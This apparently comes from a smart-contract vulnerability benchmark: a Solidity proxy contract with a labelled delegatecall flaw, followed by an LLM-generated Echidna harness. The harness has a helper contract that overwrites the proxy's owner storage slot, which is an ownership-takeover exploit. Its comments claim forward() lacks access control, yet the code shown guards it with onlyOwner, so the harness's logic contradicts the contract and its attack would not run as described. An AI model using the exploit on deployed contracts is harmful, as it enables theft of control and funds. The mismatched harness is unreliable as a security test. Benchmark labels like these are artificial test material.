/*
 * @source: https://smartcontractsecurity.github.io/SWC-registry/docs/SWC-112#proxysol
 * @author: -
 * @vulnerable_at_lines: 19
 */

pragma solidity ^0.4.24;

contract Proxy {

  address owner;

  constructor() public {
    owner = msg.sender;
  }

  modifier onlyOwner() {
    require(msg.sender == owner);
    _;
  }

  function forward(address callee, bytes _data) public onlyOwner {
    // <yes> <report> ACCESS_CONTROL
    require(callee.delegatecall(_data)); //Use delegatecall with caution and make sure to never call into untrusted contracts
  }

}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract ProxyDeployer {
  Proxy public target;
  constructor() public {
    target = new Proxy();   // owner = address(this) (the deployer), NOT the harness
  }
}

contract PwnHelper {
  // Runs via delegatecall from Proxy.forward(), so storage slot 0 is Proxy's `owner`.
  function pwn() public {
    assembly { sstore(0, caller) }   // overwrite owner with whoever called forward()
  }

  // Runs via delegatecall from Proxy.forward(); reads Proxy's owner slot and
  // reports it back to the original caller (the harness) via a callback.
  function leak() public {
    address o;
    assembly { o := sload(0) }
    msg.sender.call(abi.encodeWithSignature("record(address)", o));
  }
}

contract EchidnaHarness {
  Proxy public target;
  address public originalOwner;
  address public leaked;

  constructor() public payable {
    ProxyDeployer d = new ProxyDeployer();
    target = d.target();
    originalOwner = address(d);           // legitimate owner is the deployer, not us
    require(address(target) != address(0), "SETUP: proxy not deployed");
    require(originalOwner != address(this), "SETUP: harness is owner");
  }

  // callback used by PwnHelper.leak() to report Proxy's current owner slot value
  function record(address o) public {
    leaked = o;
  }

  function attack() public {
    PwnHelper helper = new PwnHelper();

    // Unauthorized: forward() has no access control, so we delegatecall into
    // pwn(), which overwrites Proxy's `owner` storage slot with msg.sender
    // (this harness), seizing privileged ownership.
    target.forward(address(helper), abi.encodeWithSignature("pwn()"));

    // Now delegatecall into leak() to read back the (now-corrupted) owner slot.
    target.forward(address(helper), abi.encodeWithSignature("leak()"));

    // Oracle: an unauthorized caller must NOT be able to change Proxy's owner.
    assert(leaked == originalOwner);
  }
}
